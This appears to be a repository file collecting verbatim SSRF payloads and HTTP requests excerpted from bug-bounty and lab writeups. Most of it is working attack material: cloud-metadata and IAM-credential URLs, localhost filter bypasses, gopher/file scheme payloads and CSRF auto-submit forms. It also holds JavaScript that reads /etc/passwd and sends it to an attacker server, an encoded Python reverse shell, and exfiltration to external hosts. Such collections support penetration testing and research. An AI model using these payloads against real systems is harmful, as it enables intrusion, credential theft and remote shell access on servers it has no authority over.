# Payloads — ssrf

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. SSRF via localtest.me; open-redirect filter bypasses; CSRF token bypass by switching to GET
- Researcher: @zseano
- Post: https://x.com/zseano/status/1261995808553132032
- Sources: `posts/zseano/ARCHIVE.md`, `data/x_posts.jsonl`

```
SSRF: http://localtest.me ; open URL: /%255C and /%0d/ ; CSRF: change POST→GET to drop token requirement
```

## 2. SSRF via filter bypass due to lax checking on IPs
- Source: `telegram writeups (verbatim excerpts)`

```
public function ThrowIfLocalIp(string $ip) : void {
		$localRanges = [
			'100.64.0.0/10', // See RFC 6598
			'192.0.0.0/24', // See RFC 6890
		];
		if (
			(bool)filter_var($ip, FILTER_VALIDATE_IP) &&
			(
				!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) ||
				IpUtils::checkIp($ip, $localRanges)
			)) {
			$this->logger->warning("Host $ip was not connected to because it violates local access rules");
			throw new LocalServerException('Host violates local access rules');
		}

		// Also check for IPv6 IPv4 nesting, because that's not covered by filter_var
		if ((bool)filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6) && substr_count($ip, '.') > 0) {
			$delimiter = strrpos($ip, ':'); // Get last colon
			$ipv4Address = substr($ip, $delimiter + 1);

			if (
				!filter_var($ipv4Address, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) ||
				IpUtils::checkIp($ip, $localRanges)) {
				$this->logger->warning("Host $ip was not connected to because it violates local access rules");
				throw new LocalServerException('Host violates local access rules');
			}
		}
	}
```

## 3. SSRF via filter bypass due to lax checking on IPs
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
      require 'vendor/autoload.php';
      use Symfony\Component\HttpFoundation\IpUtils;

      function ThrowIfLocalIp(string $ip) : void {
        $localRanges = [
            '100.64.0.0/10', // See RFC 6598
            '192.0.0.0/24', // See RFC 6890
        ];
        if (
            (bool)filter_var($ip, FILTER_VALIDATE_IP) &&
            (
                !filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) ||
                IpUtils::checkIp($ip, $localRanges)
            )) {
            throw new Exception('Host violates local access rules');
        }

        // Also check for IPv6 IPv4 nesting, because that's not covered by filter_var
        if ((bool)filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_IPV6) && substr_count($ip, '.') > 0) {
            $delimiter = strrpos($ip, ':'); // Get last colon
            $ipv4Address = substr($ip, $delimiter + 1);

            if (
                !filter_var($ipv4Address, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) ||
                IpUtils::checkIp($ip, $localRanges)) {
                throw new Exception('Host violates local access rules');
            }
        }
        echo "Pass";
    }
    ThrowIfLocalIp($_GET["ip"])
?>
```

## 4. Mail app - blind SSRF via smtpHost parameter
- Source: `telegram writeups (verbatim excerpts)`

```
{"imapHost":"ssl0.ovh.net","imapPort":993,"imapSslMode":"ssl","imapUser":"redacted","imapPassword":"redacter","smtpHost":"127.0.0.1","smtpPort":8080,"smtpSslMode":"none","smtpUser":"xx","smtpPassword":"xx","accountName":"Test1","emailAddress":"xxx@xxx.org"}
```

## 5. Mail app - Blind SSRF via Sierve server fonctionnality and sieveHost parameter
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /apps/mail/api/sieve/account/5 HTTP/2
Host: redacted
Cookie: redactedr
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:104.0) Gecko/20100101 Firefox/104.0
Accept: application/json, text/plain, */*
Accept-Language: fr,fr-FR;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/json
Requesttoken: redacted
Content-Length: 117
Origin: redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers

{"sieveEnabled":true,"sieveHost":"evil.org","sievePort":"80","sieveUser":"","sievePassword":"","sieveSslMode":"none"}
```

## 6. Mail app - Blind SSRF via Sierve server fonctionnality and sieveHost parameter
- Source: `telegram writeups (verbatim excerpts)`

```
{"sieveEnabled":true,"sieveHost":"127.0.0.1","sievePort":"80","sieveUser":"","sievePassword":"","sieveSslMode":"none"}
```

## 7. Mail app - blind SSRF via imapHost parameter
- Source: `telegram writeups (verbatim excerpts)`

```
POST /apps/mail/api/accounts HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:104.0) Gecko/20100101 Firefox/104.0
Accept: application/json, text/plain, */*
Accept-Language: fr,fr-FR;q=0.8,en-US;q=0.5,en;q=0.3
Accept-Encoding: gzip, deflate
Content-Type: application/json
Requesttoken: redacted
Content-Length: 333
Origin:  redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers

{"imapHost":"myimapserver.org","imapPort":993,"imapSslMode":"tls","imapUser":"xxx@xxx.org","imapPassword":"xxx","smtpHost":"mysmtpserver.org","smtpPort":465,"smtpSslMode":"tls","smtpUser":"xxx@xxx.org","smtpPassword":"xxx","accountName":"xxx@xxx.orgr","emailAddress":"xxx@xxx.org"}
```

## 8. Mail app - blind SSRF via imapHost parameter
- Source: `telegram writeups (verbatim excerpts)`

```
{"imapHost":"127.0.0.1","imapPort":<port_number>,"imapSslMode":"none","imapUser":"xxx@xxx.org","imapPassword":"xxx","smtpSslMode":"none","smtpUser":"xxx@xxx.org","smtpPassword":"xxx","accountName":"xxx@xxx.org","emailAddress":"xxx@xxx.org"}
```

## 9. SSRF vulnerability can be exploited when a hijacked aggregated api server such as metrics-server returns 30X
- Source: `telegram writeups (verbatim excerpts)`

```
2022/04/16 00:30:13 src IP: 20.51.80.40:4096
GET / HTTP/1.1
Host: 20.85.59.5
Accept: application/json, */*
Accept-Encoding: gzip
Authorization: Bearer <omitted>
User-Agent: azurepolicyaddon/v0.0.0 (linux/amd64) kubernetes/$Format

GET / HTTP/1.1
Host: 20.85.59.5
Accept: application/vnd.kubernetes.protobuf, */*
Authorization: Bearer <omitted>
User-Agent: kube-controller-manager/v1.17.13 (linux/amd64) kubernetes/f4a8e76/system:serviceaccount:kube-system:generic-garbage-collector

2022/04/16 00:34:37 src IP: 20.69.190.88:21504
GET / HTTP/1.1
Host: 20.85.59.5
Accept: application/json, */*
Accept-Encoding: gzip
Authorization: Bearer  <omitted>
User-Agent: cpmonitor/v0.0.0 (linux/amd64) kubernetes/$Format
```

## 10. Full read SSRF at  [HtUS]
- Source: `telegram writeups (verbatim excerpts)`

```
""
failed
"SyntaxError: Unexpected token a in JSON at position 0"
REQUEST SUPERREQUEST
_______________________________________
POST /latest/meta-data?/statements HTTP/1.1
X-Experience-API-Version: 1.0.3
Authorization: Basic dGVzdDp0ZXN0
host: ██████████
accept: application/json
content-type: application/json
content-length: 324
Connection: close

{"actor":{"objectType":"Agent","name":"xAPI mbox","mbox":"mailto:████"},"verb":{"id":"http://███","display":{"en-GB":"attended","en-US":"attended"}},"object":{"objectType":"Activity","id":"http://www.example.com/meetings/occurances/34534"},"id":"3b9e4565-07ac-475f-be1f-d5f590f40779"}

RESPONSE SUPERREQUEST
_______________________________________
HTTP/1.0 200 OK
accept-ranges: bytes
content-length: 326
content-type: text/plain
date: Wed, 06 Jul 2022 13:48:12 GMT
last-modified: Thu, 30 Jun 2022 09:37:12 GMT
connection: close
server: EC2ws

ami-id
ami-launch-index
ami-manifest-path
block-device-mapping/
events/
hibernation/
hostname
identity-credentials/
instance-action
instance-id
instance-life-cycle
instance-type
local-hostname
local-ipv4
mac
metrics/
network/
placement/
profile
public-hostname
public-ipv4
public-keys/
reservation-id
security-groups
services/
=======================================
REQUEST SUPERREQUEST
_______________________________________
GET /latest/meta-data?/statements?statementId=3b9e4565-07ac-475f-be1f-d5f590f40779 HTTP/1.1
X-Experience-API-Version: 1.0.3
Authorization: Basic dGVzdDp0ZXN0
host: ██████
Connection: close

RESPONSE SUPERREQUEST
_______________________________________
HTTP/1.0 200 OK
accept-ranges: bytes
content-length: 326
content-type: text/plain
date: Wed, 06 Jul 2022 13:48:12 GMT
last-modified: Thu, 30 Jun 2022 09:37:12 GMT
connection: close
server: EC2ws

ami-id
ami-launch-index
ami-manifest-path
block-device-mapping/
events/
hibernation/
hostname
identity-credentials/
instance-action
instance-id
instance-life-cycle
instance-type
local-hostname
local-ipv4
mac
metrics/
network/
placement/
profile
public-hostname
public-ipv4
public-keys/
reservation-id
security-groups
services/
=======================================
```

## 11. SSRF ACCESS AWS METADATA -
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v1/download-url?url=http://█████/latest/meta-data/ HTTP/1.1
Host: ████████
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Access-Control-Allow-Origin: *
Referer: https://████/
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
Connection: close
```

## 12. SSRF to RCE via Redis using Gopher Protocol
- Source: `telegram writeups (verbatim excerpts)`

```
🧑💻 Attacker
    |
    | SSRF Payload (Gopher)
    v
🌐 Vulnerable Web App (SSRF)
    |
    | Gopher Request to Redis Server
    v
🧠 Redis Server (No Auth, Exposed to internal network)
    |
    | Writes malicious cron job or SSH key
    v
💥 Code Execution
```

## 13. SSRF to RCE via Redis using Gopher Protocol
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
// Very bad practice
$url = $_GET['url'];
echo file_get_contents($url);
?>
```

## 14. SSRF to RCE via Redis using Gopher Protocol
- Source: `telegram writeups (verbatim excerpts)`

```
gopher://127.0.0.1:6379/_PING
gopher://localhost:25/_HELO
gopher://169.254.169.254:80/_GET /latest/meta-data/
```

## 15. How Does One CVE Lead to XSS, Redirect, and SSRF
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/dashboards/../../../../etc/passwd HTTP/1.1
Host: vulnerable-grafana.com
```

## 16. Escalating XSS in PhantomJS Image Rendering to SSRF/Local-File Read
- Source: `telegram writeups (verbatim excerpts)`

```
function reqListener () {
    var encoded = encodeURI(this.responseText);
    var b64 = btoa(this.responseText);
    var raw = this.responseText;
    document.write('<iframe src="https://xss.buer.haus/exfil?data='+b64+'"></iframe>');
} 
var oReq = new XMLHttpRequest(); 
oReq.addEventListener("load", reqListener); 
oReq.open("GET", "file:///var/task/[redacted].html"); 
oReq.send();
```

## 17. The Bouncer Who Only Read IPv4
- Source: `telegram writeups (verbatim excerpts)`

```
# Baseline: literal private IP? Blocked. Good bouncer.
GET /?http://127.0.0.1:8080/           → 400 "Private IPs are forbidden"
# Baseline 2: public IPv4 on an internal port — validation covers this
GET /?http://1.1.1.1:3306/probe        → 500 "Failed to connect to 1.1.1.1:3306"
# The bypass: my dual-stack hostname, same port
GET /?http://<redacted>.duckdns.org:3306/probe
                                       → 500 "curl_exec error: Received HTTP/0.9
                                          when not allowed"
```

## 18. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
// Basic SSRF Payloads:
Use these payloads to initiate basic SSRF testing by attempting to fetch internal resources.
http://localhost
http://127.0.0.1
http://internal-server
http://metadata.google.internal/computeMetadata/v1/
```

## 19. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
// File Retrieval Payloads:
Test SSRF by attempting to read files from the server.
file:///etc/passwd
file:///etc/hostname
file:///etc/hosts
```

## 20. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
// DNS Interaction Payloads:
Utilize payloads to interact with DNS services and gather information.
http://attacker-controlled-domain.com
http://attacker-controlled-domain.com:80
http://attacker-controlled-domain.com:443
```

## 21. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
// IPv6 Based Payloads:
Test SSRF vulnerabilities with IPv6 addresses.
http://[::]:80
http://[::1]:80
http://0:0:0:0:0:ffff:7f00:1
```

## 22. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
//Testing Local Services:
Test SSRF by targeting common internal services.
http://127.0.0.1:22
http://localhost:3306
http://internal-service.local:8080
```

## 23. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /fetch HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

## 24. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /latest/meta-data/iam/security-credentials/ HTTP/1.1
Host: 169.254.169.254
```

## 25. Server-Side Request Forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.URL;
import java.util.regex.Pattern;
public class SecureSSRF {
public static void main(String[] args) {
try {
// Get user-input URL
System.out.print("Enter URL: ");
BufferedReader reader = new BufferedReader(new InputStreamReader(System.in));
String inputURL = reader.readLine();
// Validate URL format to prevent SSRF
if (isValidURL(inputURL)) {
// Fetch and display content from the provided URL
URL url = new URL(inputURL);
BufferedReader in = new BufferedReader(new InputStreamReader(url.openStream()));
String inputLine;
while ((inputLine = in.readLine()) != null) {
System.out.println(inputLine);
}
in.close();
} else {
System.out.println("Invalid URL format.");
}
} catch (Exception e) {
e.printStackTrace();
}
}
// Function to validate URL format
private static boolean isValidURL(String url) {
String regex = "^https?://.*$";
return Pattern.matches(regex, url);
}
}
```

## 26. 1704024
- Source: `telegram writeups (verbatim excerpts)`

```
GET http://9eoecirvai3o4lsdrpqzvyia71dr1g.oastify.com/ HTTP/1.1
Host: www.██████
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://www.██████/
Upgrade-Insecure-Requests: 1
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: same-origin
Sec-Fetch-User: ?1
Te: trailers
Connection: close
```

## 27. connect.8x8.com
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v2/chats/image-check HTTP/1.1
Host: connect.8x8.com
… …
Content-Type: application/json
Content-Length: 41

{"url":"http://127.0.0.1:/?a=a.png"}
```

## 28. 1890719
- Source: `telegram writeups (verbatim excerpts)`

```
XML-RPC server accepts POST requests only.
```

## 29. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
url=http://127.0.0.1/
url=http://localhost/
url=http://169.254.169.254/        # cloud metadata endpoint — stop and look, don't harvest
```

## 30. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
http://0.0.0.0/
http://0/
http://127.1/
http://2130706433/          # decimal
http://0x7f000001/          # hex
http://[::1]/               # IPv6 loopback
http://127.0.0.1.nip.io/    # resolves to 127.0.0.1 via a public DNS
```

## 31. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
http://expected-host.com@127.0.0.1/
http://127.0.0.1#@expected-host.com/
http://expected-host.com:80@169.254.169.254/
```

## 32. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
file:///etc/passwd
gopher://127.0.0.1:6379/_...     # can speak to Redis/SMTP etc. — powerful, test with great care
dict://127.0.0.1:11211/
```

## 33. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
<form action="https://target.com/account/email" method="POST">
  <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit()</script>
```

## 34. The Requests You Didn’t Send
- Source: `telegram writeups (verbatim excerpts)`

```
<form action="https://target.com/api/profile" method="POST" enctype="text/plain">
  <input name='{"email":"attacker@evil.com","x":"' value='"}'>
</form>
<script>document.forms[0].submit()</script>
```

## 35. Hacking NASA
- Source: `telegram writeups (verbatim excerpts)`

```
function a(){
   alert('cross site alert');
}
```

## 36. - **Author/Published (RSS):** MuhammedMoslaam / Thu, 05 Nov 2026 23:19:26 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "url": "http://127.0.0.1:80/",
  "events": ["project.created"]
}
```

## 37. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/fetch-preview HTTP/1.1
Host: example.com
Content-Type: application/json
```

## 38. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
Researcher
    |
    | Supplies a URL
    v
Web Application
    |
    | Backend makes request
    v
Internal / External Destination
    |
    | Response
    v
Web Application
    |
    v
Researcher
```

## 39. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/import HTTP/1.1
Host: target.example
Content-Type: application/json
```

## 40. - **Author/Published (RSS):** Sumit Raj / Sun, 25 Oct 2026 19:11:08 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
url = request.args.get("url")
if "localhost" in url:    
    return "Blocked", 403
if "127.0.0.1" in url:    
    return "Blocked", 403
response = requests.get(url)
```

## 41. Who Needs VPN?? SSRF Already inside
- Source: `telegram writeups (verbatim excerpts)`

```
Attacker (unauthenticated)
        ↓
GET /api/v1/home/GetSwaggerEndpoints?swaggerUrl=http://10.0.1.1/
        ↓
plasma-coreapi.example.com
        ↓  [internal network hop]
10.0.1.1 — Juniper SRX1600 J-Web Admin Panel
        → HTML returned = admin login accessible
        → Port 830 NETCONF reachable
        → Potential: full firewall takeover
```

## 42. Update on CM.com SSRF that was reported to Intigriti Bug Bounty Platform
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$url = $_GET['url'];
$content = file_get_contents($url);
echo $content;
?>
```

## 43. Update on CM.com SSRF that was reported to Intigriti Bug Bounty Platform
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
// Get the URL from user input (vulnerable parameter)
$url = $_GET['url'];
// Fetch content from the provided URL (SSRF vulnerability)
$content = file_get_contents($url);
// Display the fetched content
echo $content;
?>
```

## 44. SSRF! : Get notified on discord whenever you have an SSRF
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
date_default_timezone_set('Asia/Kolkata'); //Change this if you need to
$date = date('Y-m-d H:i:s');
$ip_address = $_SERVER['REMOTE_ADDR'];
$user_agent = $_SERVER['HTTP_USER_AGENT'];
$endpoint = $_SERVER['REQUEST_URI'];
$log_message = "**Seems like you have a HIT**\n
```

## 45. How I Turned a Low Blind SSRF Into a Critical Vulnerability With Strategic Impact Escalation
- Source: `telegram writeups (verbatim excerpts)`

```
POST /profile HTTP/2
Host: account.redacted.com
Content-Type: multipart/form-data; boundary=---------------------------154478894334976744053178475009
-----------------------------154478894334976744053178475009
Content-Disposition: form-data; name="first_name"
Attacker
-----------------------------154478894334976744053178475009
Content-Disposition: form-data; name="last_name"
Attacker
-----------------------------154478894334976744053178475009
Content-Disposition: form-data; name="profile_picture_url"
https://scontent.fcai19-12.fna.fbcdn.net/v/t39.30808-1/465664427_1119561922865378_4789856880901123456_n.jpg
-----------------------------154478894334976744053178475009
```

## 46. How I Turned a Low Blind SSRF Into a Critical Vulnerability With Strategic Impact Escalation
- Source: `telegram writeups (verbatim excerpts)`

```
http://169.254.169.254/latest/meta-data/block-device-mapping/
http://169.254.169.254/latest/meta-data/security-groups
http://169.254.169.254/latest/dynamic/instance-identity/document
http://169.254.169.254/latest/meta-data/iam/info
http://169.254.169.254/latest/meta-data/mac
http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
http://169.254.169.254/latest/dynamic/instance-identity/signature
http://169.254.169.254/latest/dynamic/instance-identity/pkcs7
http://169.254.169.254/latest/dynamic/instance-identity/rsa2048
```

## 47. How I Turned a Low Blind SSRF Into a Critical Vulnerability With Strategic Impact Escalation
- Source: `telegram writeups (verbatim excerpts)`

```
echo "POC By Drakenkun & Bedo" > POC.txt
aws s3 CP POC.txt s3://<bucket's_name>
```

## 48. Server-side request forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118
stockApi=http://stock.weliketoshop.net:8080/product/stock/check%3FproductId%3D6%26storeId%3D1
```

## 49. Server-side request forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118
stockApi=http://localhost/admin
```

## 50. Server-side request forgery (SSRF)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /product/stock HTTP/1.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 118
stockApi=http://192.168.0.68/admin
```

## 51. Blind SSRF Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
POST /xmlrpc.php HTTP/1.1
Host: vulnerable-wordpress-site.com
Content-Type: application/xml
Content-Length: 91
<?xml version="1.0"?>
<methodCall>
  <methodName>system.listMethods</methodName>
  <params></params>
</methodCall>
```

## 52. Blind SSRF Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
POST /xmlrpc.php HTTP/1.1
Host: vulnerable-wordpress-site.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 345
<?xml version="1.0"?>
<methodCall>
  <methodName>pingback.ping</methodName>
  <params>
    <param>
      <value><string>http://attacker.com/log</string></value> <!-- Attacker's server to log requests -->
    </param>
    <param>
      <value><string>http://internal-server.local/</string></value> <!-- Internal service being targeted -->
    </param>
  </params>
</methodCall>
```

## 53. Member-only story
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/fetch-content
{
  "url": "http://example.com/data"
}
```

## 54. CVE-2025–68600: The Ronin’s Path Breaking WordPress Security with My First Validated Discovery
- Source: `telegram writeups (verbatim excerpts)`

```
function link_library_reciprocal_link_checker() {
 // ❌ No check_ajax_referer()
 // ❌ No current_user_can('manage_options')
$link_index = $_POST['index'];
// Fetch the stored URL from the database
 $link_url = $wpdb->get_var(
 $wpdb->prepare("SELECT link_url FROM $wpdb->links WHERE link_id = %d", $link_index)
 );
// Server makes an outbound HTTP request to whatever URL is stored
 $response = wp_remote_get($link_url);
 …
}
```

## 55. CVE-2025–68600: The Ronin’s Path Breaking WordPress Security with My First Validated Discovery
- Source: `telegram writeups (verbatim excerpts)`

```
fetch('/wp-admin/admin-ajax.php', {
    method: 'POST',
    headers: {
        'Content-Type': 'application/x-www-form-urlencoded'
    },
    body: new URLSearchParams({
        'action': 'link_library_recipbrokencheck',
        'mode': 'broken',
        'index': '1'  // Points to the stored Collaborator URL in the DB
    })
})
.then(response => response.text())
.then(data => console.log('Result:', data))
.catch(error => console.error('Error:', error));
```

## 56. CVE-2025–68600: The Ronin’s Path Breaking WordPress Security with My First Validated Discovery
- Source: `telegram writeups (verbatim excerpts)`

```
index=1 → http://127.0.0.1:22   → "Redirected"    ✅ SSH is OPEN
index=2 → http://127.0.0.1:3306 → "Redirected"    ✅ MySQL is OPEN
index=3 → http://127.0.0.1:9999 → "Unreachable"   ❌ Port CLOSED
```

## 57. CVE-2025–68600: The Ronin’s Path Breaking WordPress Security with My First Validated Discovery
- Source: `telegram writeups (verbatim excerpts)`

```
function link_library_reciprocal_link_checker() {
    // 1. Verify the nonce
    check_ajax_referer('link_library_recipbrokencheck', '_ajax_nonce');
    // 2. Enforce proper capability
    if (!current_user_can('manage_options')) {
        wp_send_json_error('Unauthorized', 403);
        wp_die();
    }
    // 3. (Optional but recommended) Validate/allowlist the URL before fetching
    $link_url = ...; // retrieve from DB
    if (!wp_http_validate_url($link_url) || /* allowlist check */ false) {
        wp_send_json_error('Invalid URL', 400);
        wp_die();
    }
    $response = wp_remote_get($link_url);
    ...
}
```

## 58. Unveiling The Techniques Of Finding Blind & Time based SSRF In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
    <body>
        <b>Exfiltration via Blind SSRF</b>
        <script>
        var readfile = new XMLHttpRequest(); // Read the local file
        var exfil = new XMLHttpRequest(); // Send the file to our server
        readfile.open("GET","file:///etc/passwd", true); 
        readfile.send();
        readfile.onload = function() {
            if (readfile.readyState === 4) {
                var url = 'http://<SERVICE IP>:<PORT>/?data='+btoa(this.response);
                exfil.open("GET", url, true);
                exfil.send();
            }
        }
        readfile.onerror = function(){document.write('<a>Oops!</a>');}
        </script>
     </body>
</html>
```

## 59. Unveiling The Techniques Of Finding Blind & Time based SSRF In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
sudo nc -nlvp 9090
Listening on 0.0.0.0 9090
GET /?data=cm9vdDp4OjA6MDpyb290Oi9yb290Oi9iaW4vYmFzaApkYWVtb246eDoxOjE6ZGFlbW9uOi91c3Ivc2JpbjovdXNyL3NiaW4vbm9sb2dpbgpiaW46eDoyOjI6YmluOi9iaW46L3Vzci9zYmluL25vbG9naW4Kc3lzOng6MzozOnN5czovZGV2Oi91c3Ivc2Jpbi9ub2xvZ2luCnN5bmM6eDo0OjY1NTM0OnN5bmM6L2JpbjovYmluL3N5bmMKZ2FtZXM6eDo1OjYwOmdhbWVzOi91c3IvZ2FtZXM6L3Vzci9zYmluL25vbG9naW4KbWFuOng6NjoxMjptYW46L3Zhci9jYWNoZS9tYW46L3Vzci9zYmluL25vbG9naW4KbHA6eDo3Ojc6bHA6L3Zhci9zcG9vbC9scGQ6L3Vzci9zYmluL25vbG9naW4KbWFpbDp4Ojg6ODptYWlsOi92YXIvbWFpbDovdXNyL3NiaW4vbm9sb2dpbgpuZXdzOng6OTo5Om5ld3M6L3Zhci9zcG9vbC9uZXdzOi91c3Ivc2Jpbi9ub2xvZ2luCnV1Y3A6eDoxMDoxMDp1dWNwOi92YXIvc3Bvb2wvdXVjcDovdXNyL3NiaW4vbm9sb2dpbgpwcm94eTp4OjEzOjEzOnByb3h5Oi9iaW46L3Vzci9zYmluL25vbG9naW4Kd3d3LWRhdGE6eDozMzozMzp3d3ctZGF0YTovdmFyL3d3dzovdXNyL3NiaW4vbm9sb2dpbgpiYWNrdXA6eDozNDozNDpiYWNrdXA6L3Zhci9iYWNrdXBzOi91c3Ivc2Jpbi9ub2xvZ2luCmxpc3Q6eDozODozODpNYWlsaW5nIExpc3QgTWFuYWdlcjovdmFyL2xpc3Q6L3Vzci9zYmluL25vbG9naW4KaXJjOng6Mzk6Mzk6aXJjZDovdmFyL3J1bi9pcmNkOi91c3Ivc2Jpbi9ub2xvZ2luCmduYXRzOng6NDE6NDE6R25hdHMgQnVnLVJlcG9ydGluZyBTeXN0ZW0gKGFkbWluKTovdmFyL2xpYi9nbmF0czovdXNyL3NiaW4vbm9sb2dpbgpub2JvZHk6eDo2NTUzNDo2NTUzNDpub2JvZHk6L25vbmV4aXN0ZW50Oi91c3Ivc2Jpbi9ub2xvZ2luCl9hcHQ6eDoxMDA6NjU1MzQ6Oi9ub25leGlzdGVudDovdXNyL3NiaW4vbm9sb2dpbgo= HTTP/1.1
Origin: file://
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/534.34 (KHTML, like Gecko) wkhtmltopdf Safari/534.34
Accept: */*
Connection: Keep-Alive
Accept-Encoding: gzip
Accept-Language: en,*
Host: 10.10.14.221:9090
```

## 60. Unveiling The Techniques Of Finding Blind & Time based SSRF In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
    <body>
        <b>Reverse Shell via Blind SSRF</b>
        <script>
        var http = new XMLHttpRequest();
        http.open("GET","http://internal.app.local/load?q=http::////127.0.0.1:5000/runme?x=export%2520RHOST%253D%252210.10.14.221%2522%253Bexport%2520RPORT%253D%25229090%2522%253Bpython%2520-c%2520%2527import%2520sys%252Csocket%252Cos%252Cpty%253Bs%253Dsocket.socket%2528%2529%253Bs.connect%2528%2528os.getenv%2528%2522RHOST%2522%2529%252Cint%2528os.getenv%2528%2522RPORT%2522%2529%2529%2529%2529%253B%255Bos.dup2%2528s.fileno%2528%2529%252Cfd%2529%2520for%2520fd%2520in%2520%25280%252C1%252C2%2529%255D%253Bpty.spawn%2528%2522%252Fbin%252Fsh%2522%2529%2527", true); 
        http.send();
        http.onerror = function(){document.write('<a>Oops!</a>');}
        </script>
    </body>
</html>
```

## 61. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s -L http://10.129.164.131
HTTP/1.0 302 FOUND
Content-Type: text/html; charset=utf-8
Content-Length: 242
Location: http://10.129.164.131/load?q=index.html
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Mon, 18 Oct 2021 10:20:27 GMT
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 153
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Mon, 18 Oct 2021 10:20:27 GMT
<html>
<!-- ubuntu-web.lalaguna.local & internal.app.local load resources via q parameter -->
<body>
<h1>Bad App</h1>
<a>Hello World!</a>
</body>
</html>
```

## 62. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
Connection received on 10.129.164.131:49852
GET / HTTP/1.1
Accept-Encoding: identity
Host: <VPN/TUN Adapter IP>:8080
User-Agent: Python-urllib/3.8
Connection: close
```

## 63. Unveiling The Techniques Of Finding Server-Side Request Forgery (SSRF) In Web Applications (with a…
- Source: `telegram writeups (verbatim excerpts)`

```
curl -i -s "http://10.129.164.131/load?q=ftp://<VPN/TUN Adapter IP>/index.html"
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Content-Length: 41
Server: Werkzeug/2.0.2 Python/3.8.12
Date: Thu, 21 Mar 2024 11:21:09 GMT
<html>
</body>
<a>SSRF</a>
<body>
